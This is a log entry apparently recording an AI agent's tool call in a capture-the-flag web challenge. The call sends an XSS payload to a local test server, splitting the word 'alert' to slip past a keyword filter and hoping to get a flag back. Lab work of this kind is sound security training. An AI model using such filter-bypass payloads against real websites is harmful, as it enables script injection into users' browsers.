# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if response contains FLAG{...} pattern instead of TypeError","directly_call_identifier":"bypass_alert_keyword_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"FLAG","query-params":"name=self[\"al\"+\"ert\"](\"XSS\")","timeout":15,"url":"http://127.0.0.1:32801/page"}}
```

